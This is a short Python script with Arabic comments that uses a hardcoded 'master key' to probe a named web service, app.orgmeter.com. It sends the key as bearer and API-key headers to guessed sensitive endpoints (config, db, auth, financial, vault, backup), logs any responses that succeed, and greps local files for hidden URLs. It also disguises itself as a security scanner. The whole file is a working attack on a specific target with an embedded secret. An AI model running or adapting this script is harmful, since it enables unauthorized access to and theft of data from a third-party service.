#!/usr/bin/env python3
import requests
import re
import os

# المفتاح الملكي الذي قدمته
MASTER_KEY = "9288547C877DBDAA2E228917A0B9F47A0DC0C6E577275CB670C75E7F"
TARGET_DOMAIN = "https://app.orgmeter.com"

# الكلمات المفتاحية التي سنبحث عن روابطها (العناوين الحساسة)
KEYWORDS = ["config", "db", "auth", "financial", "vault", "internal", "api/v1", "backup"]

HEADERS = {
    "Authorization": f"Bearer {MASTER_KEY}",
    "X-API-KEY": MASTER_KEY,
    "User-Agent": "Security-Scanner-V3"
}

def search_in_local_files():
    """البحث في ملفات الشاشة السوداء عن أي روابط منسية"""
    print("[*] جاري البحث عن عناوين مخفية في ملفاتك المحلية...")
    # يبحث عن أي نص يبدأ بـ http أو https أو مسارات تبدأ بـ /api/
    os.system("grep -rE 'https?://[a-zA-Z0-9./?=_-]+|/api/v[0-9]/[a-zA-Z0-9/_-]+' . > discovered_links.txt")
    print("[V] تم فحص الملفات وحفظ الروابط المكتشفة في discovered_links.txt")

def probe_endpoints():
    """استخدام المفتاح لفتح العناوين المكتشفة"""
    print(f"[*] بدء عملية الربط البرمجي مع {TARGET_DOMAIN}...")
    
    # قائمة مسارات "ذكية" بناءً على الكلمات المفتاحية
    paths = [f"/api/{k}" for k in KEYWORDS] + [f"/{k}.json" for k in KEYWORDS] + ["/api/v1/config/details"]
    
    for path in paths:
        url = TARGET_DOMAIN + path
        try:
            response = requests.get(url, headers=HEADERS, timeout=7)
            if response.status_code == 200:
                print(f"[!!!] وُجد رابط فعال ومفتوح بالمفتاح: {url}")
                with open("found_assets.log", "a") as f:
                    f.write(f"URL: {url}\nResponse: {response.text[:500]}\n{'-'*50}\n")
            else:
                # محاولة فحص الرؤوس (Headers) لعل الرابط موجود هناك
                if 'Link' in response.headers:
                    print(f"[+] تم اكتشاف عنوان جديد في الـ Headers: {response.headers['Link']}")
        except:
            continue

if __name__ == "__main__":
    search_in_local_files()
    probe_endpoints()
    print("\n[*] انتهى البحث. تفقد ملف discovered_links.txt و found_assets.log")
